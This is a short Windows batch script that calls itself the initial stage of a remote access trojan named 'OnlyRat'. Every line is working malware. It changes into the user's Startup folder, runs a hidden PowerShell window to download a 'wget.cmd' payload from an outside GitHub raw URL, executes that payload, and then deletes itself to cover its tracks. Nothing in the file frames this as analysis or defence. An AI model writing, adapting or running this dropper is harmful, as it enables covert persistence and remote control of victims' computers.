@echo off
@REM Initial stagger for OnlyRat
@REM Created by : COSMO
@REM move into startup directory
@REM Get the initial directory
set "INITIALPATH=%cd%"
cd C:/Users/%username%/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup
@REM write payloads to startup
powershell powershell.exe -windowstyle hidden Invoke-WebRequest -Uri "https://raw.githubusercontent.com/dktemmy/RAT/master/Resources/wget.cmd" -OutFile "wget.cmd"
powershell ./wget.cmd
cd "%INITIALPATH%"
del initial.cmd
